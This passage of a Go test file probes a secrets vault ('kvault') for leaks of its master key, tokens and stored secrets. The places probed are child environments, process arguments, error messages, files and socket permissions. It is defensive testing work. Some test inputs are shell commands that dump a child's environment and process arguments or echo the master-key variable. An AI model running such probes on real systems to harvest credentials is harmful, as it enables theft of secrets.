	st, _ := newTestStore(t)
	dir, err := os.MkdirTemp("", "k12")
	if err != nil {
		t.Fatal(err)
	}
	defer os.RemoveAll(dir)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 2)
	ln, err := listenUnix(filepath.Join(dir, "admin.sock"), 0o600)
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			c.Close()
		}
	}()
	if l2, err := listenUnix(filepath.Join(dir, "admin.sock"), 0o600); err == nil {
		l2.Close()
		t.Error("ATTACK: a second kvault can start in the same directory and write the same audit.log")
	}
	if m := adv12Mode(t, filepath.Join(dir, "admin.sock")); m&0o077 != 0 {
		t.Errorf("ATTACK: admin.sock is mode %o: other users can approve requests", m)
	}
	// What that guard prevents (shown, not counted as an attack):
	a1, f1, _ := OpenAudit(logPath, st.auditKey)
	a2, f2, _ := OpenAudit(logPath, st.auditKey)
	defer f1.Close()
	defer f2.Close()
	a1.Log(&AuditEntry{Mode: "one", Decision: "allow"})
	a2.Log(&AuditEntry{Mode: "two", Decision: "allow"})
	b, _ := os.ReadFile(logPath)
	if _, _, verr := VerifyAudit(bytes.NewReader(b), st.auditKey); verr != nil {
		t.Logf("note: without the socket guard two writers break the chain (%v)", verr)
	}
}

// ---------- 5. where plaintext and keys can end up ----------

// The command behind a --from-command secret, and whatever it starts,
// inherits kvault's environment.
func TestAdv12_FromCommandInheritsMasterKey(t *testing.T) {
	key := make([]byte, 32)
	rand.Read(key)
	k64 := base64.StdEncoding.EncodeToString(key)
	t.Setenv(masterKeyEnv, k64)
	dir := t.TempDir()
	st, err := InitStore(dir, Config{KeySource: "env"})
	if err != nil {
		t.Fatal(err)
	}
	core := NewCore(st, NewAudit(io.Discard, st.auditKey), NewApprovals(time.Second), false)
	defer core.Close()
	sec := &Secret{Name: "x", From: "command", Created: time.Now()}
	out, err := core.materialize(sec, []byte(`printf 'seen:%s' "$`+masterKeyEnv+`"`))
	if err != nil {
		return // held: the command saw no master key, so it printed too little to be a secret
	}
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(out), k64) {
		t.Errorf("ATTACK: the --from-command child process has $%s in its environment: any helper it runs (a secret-manager CLI, its plugins, its crash reporter) holds the key to every stored secret", masterKeyEnv)
	}
}

// `kvault run -- COMMAND` exists to hand an untrusted command a session
// token and nothing else.
func TestAdv12_RunChildEnvironment(t *testing.T) {
	const sessTok = "kva_SESSIONTOKENSESSIONTOKENSESSIONTOKEN000"
	const loginTok = "kvh_LOGINTOKENLOGINTOKEN.SIGSIGSIG"
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodPost && r.URL.Path == "/v1/sessions":
			w.WriteHeader(http.StatusCreated)
			json.NewEncoder(w).Encode(map[string]string{"id": "abc", "token": sessTok})
		case r.URL.Path == "/ca.pem":
			io.WriteString(w, "-----BEGIN CERTIFICATE-----\nAAAA\n-----END CERTIFICATE-----\n")
		default:
			w.WriteHeader(http.StatusNoContent)
		}
	}))
	defer srv.Close()
	dir := t.TempDir()
	os.WriteFile(clientFile(dir), mustJSON(clientState{Server: srv.URL, Token: loginTok, Email: "a@b.test"}), 0o600)
	key := base64.StdEncoding.EncodeToString(bytes.Repeat([]byte{7}, 32))
	t.Setenv(masterKeyEnv, key)
	t.Setenv(keyCommandEnv, "aws kms decrypt --ciphertext-blob fileb:///etc/kvault/key.enc")
	out := filepath.Join(t.TempDir(), "env.txt")
	psOut := filepath.Join(t.TempDir(), "ps.txt")
	if err := runChild(dir, []string{"--", "sh", "-c", "env > " + out + "; ps -o args= -p $$ -p $PPID > " + psOut + " 2>/dev/null; true"}); err != nil {
		t.Fatal(err)
	}
	env, _ := os.ReadFile(out)
	if len(env) == 0 {
		t.Fatal("setup: child wrote nothing")
	}
	if bytes.Contains(env, []byte(key)) {
		t.Errorf("ATTACK: the command started by `kvault run` has $%s in its environment: the agent holds the master key", masterKeyEnv)
	}
	if bytes.Contains(env, []byte(keyCommandEnv+"=")) {
		t.Errorf("ATTACK: the command started by `kvault run` inherits $%s (how to fetch the master key)", keyCommandEnv)
	}
	if bytes.Contains(env, []byte(loginTok)) {
		t.Error("ATTACK: the person's 12-hour login token is in the child's environment")
	}
	if ps, _ := os.ReadFile(psOut); bytes.Contains(ps, []byte(sessTok)) || bytes.Contains(ps, []byte(loginTok)) {
		t.Error("ATTACK: a token is visible in process arguments")
	}
	for _, name := range []string{"server-ca.pem", "server-ca-bundle.pem", "client.json"} {
		if b, _ := os.ReadFile(filepath.Join(dir, name)); bytes.Contains(b, []byte(sessTok)) {
			t.Errorf("ATTACK: the session token was written to %s", name)
		}
	}
	if m := adv12Mode(t, clientFile(dir)); m&0o077 != 0 {
		t.Errorf("client.json is mode %o", m)
	}
}

// Errors from storing a malformed credential must not quote it.
func TestAdv12_ParseErrorsDoNotQuoteTheValue(t *testing.T) {
	st, _ := newTestStore(t)
	const M = "S3CR3T-MARKER-9f8e7d6c"
	inputs := []string{
		M,
		`{"client_secret":"` + M,
		`{"client_secret":"` + M + `"}`,
		`{"client_secret":"` + M + `","token_url":"http://user:` + M + `@[bad"}`,
		`{"token_url":"ftp://` + M + `@host/x","client_id":"a","client_secret":"` + M + `"}`,
		`{"token_url":"https://host/x?key=` + M + `","client_id":"a","client_secret":7}`,
		`{"client_secret":` + "12345678901234567890123456789012345678901234567890" + `}`,
		`{"key":"` + M + `","payload":123}`,
		`{"key":"` + M + `","sign_header":"x","payload":"{nope}` + M + `"}`,
		`{"key":"` + M + `","sign_header":"` + M + `\r\n","payload":"{method}"}`,
		`{"secret_access_key":"` + M + `","region":7}`,
		`{"access_key_id":"` + M + `","secret_access_key":"` + M + `","region":"` + M + `","service":"x","role_arn":"` + M + `"}`,
		`{"api_key":"` + M + `","secret":"` + M + `","algorithm":"` + M + `"}`,
		`{"api_key":"` + M + `","secret":"-----BEGIN PRIVATE KEY-----\n` + M + `\n-----END PRIVATE KEY-----","algorithm":"rsa"}`,
		`{"api_key":"` + M + `","secret":"` + M + `","algorithm":"ed25519"}`,
		`{"mint":{"url":"http://` + M + `:pw@h/","headers":{"Authorization":"Bearer ` + M + `"}},"token_field":"` + M + `"}`,
		`{"mint":{"url":"https://h/` + M + `\u0000"},"token_field":""}`,
		`[` + `"` + M + `"]`,
		`"` + M + `"`,
		M + "=" + M + "; bad name=" + M,
		"sid",
		";" + M,
		M + "\x00=" + M,
	}
	for _, kind := range []string{"oauth", "dynamic", "sigv4", "hmac", "sts", "sigquery", "cookies"} {
		for _, in := range inputs {
			err := st.SetSecret(SecretSpec{Name: "x", Kind: kind, Value: []byte(in), Hosts: []string{"h.example.com"}})
			if err != nil && strings.Contains(err.Error(), M) {
				t.Errorf("ATTACK: storing a malformed %s credential prints it back: %v", kind, err)
			}
		}
	}
	// A too-short static value.
	if err := st.SetSecret(static("y", "short", "h.example.com")); err == nil || strings.Contains(err.Error(), "short") && !strings.Contains(err.Error(), "at least") {
		t.Errorf("short static value: %v", err)
	}
}

// Nothing that lists or describes the store carries a value, a token or key
// material, and the store file holds no plaintext in any simple encoding.
func TestAdv12_NoPlaintextAtRestOrInListings(t *testing.T) {
	st, dir := newTestStore(t)
	tok := adv12Populate(t, st)
	vals := []string{testSecret, "another-secret-value-123456", "idp-client-secret-xyz", tok}
	raw, _ := os.ReadFile(filepath.Join(dir, storeFile))
	cfg, _ := os.ReadFile(filepath.Join(dir, configFile))
	for _, v := range vals {
		for name, enc := range map[string]string{"plain": v, "base64": base64.StdEncoding.EncodeToString([]byte(v)), "hex": hex.EncodeToString([]byte(v))} {
			if bytes.Contains(raw, []byte(enc)) || bytes.Contains(cfg, []byte(enc)) {
				t.Errorf("ATTACK: a value is on disk in %s", name)
			}
		}
	}
	mk, _ := os.ReadFile(filepath.Join(dir, masterKeyFile))
	if bytes.Contains(raw, bytes.TrimSpace(mk)) || bytes.Contains(cfg, bytes.TrimSpace(mk)) {
		t.Error("ATTACK: the master key is in store.json or config.json")
	}
	listing := fmt.Sprintf("%+v %+v %+v", st.Settings(), st.ListAgents(), st.Passkeys())
	for _, s := range st.ListSecrets() {
		cp := *s
		cp.Nonce, cp.Cipher = nil, nil
		listing += fmt.Sprintf("%+v", cp)
	}
	for _, v := range vals {
		if strings.Contains(listing, v) {
			t.Errorf("ATTACK: a listing contains a value or token")
		}
	}
	// Errors from a store that cannot be opened name no key material.
	os.WriteFile(filepath.Join(dir, masterKeyFile), []byte(base64.StdEncoding.EncodeToString(bytes.Repeat([]byte{0x41}, 32))), 0o600)
	if _, err := OpenStore(dir); err == nil {
		t.Error("ATTACK: the store opened under a different master key")
	} else if strings.Contains(err.Error(), "QUFB") {
		t.Errorf("ATTACK: the error quotes key material: %v", err)
	}
	os.WriteFile(filepath.Join(dir, masterKeyFile), []byte("PRIVATE-KEY-MATERIAL-NOT-BASE64!!"), 0o600)
	if _, err := OpenStore(dir); err == nil || strings.Contains(err.Error(), "PRIVATE-KEY-MATERIAL") {
		t.Errorf("ATTACK: a malformed master key is quoted in the error: %v", err)
	}
}

// The key command's own output (the master key) must not surface in errors.
func TestAdv12_KeyCommandOutputNotInErrors(t *testing.T) {
	t.Setenv(masterKeyEnv, "")
	dir := t.TempDir()
	saveConfig(dir, Config{KeySource: "command"})
	for _, cmd := range []string{
		"echo KEYMATERIAL-ON-STDOUT; exit 3",
		"echo KEYMATERIAL-ON-STDERR >&2; exit 3",
		"echo KEYMATERIAL-WRONG-LENGTH",
	} {
		t.Setenv(keyCommandEnv, cmd)
		_, err := masterKey(dir)
		if err == nil {
			t.Errorf("%q yielded a key", cmd)
		} else if strings.Contains(err.Error(), "KEYMATERIAL") {
			t.Errorf("ATTACK: the key command's output is quoted in an error: %v", err)
		}
	}
}

// adv12Side returns the name (relative to dir) of the side file kvault
// wrote for a pattern; side files carry a timestamp now.
func adv12Side(dir, pattern string) string {
	m, _ := filepath.Glob(filepath.Join(dir, pattern))
	if len(m) == 0 {
		return pattern
	}
	return filepath.Base(m[0])
}
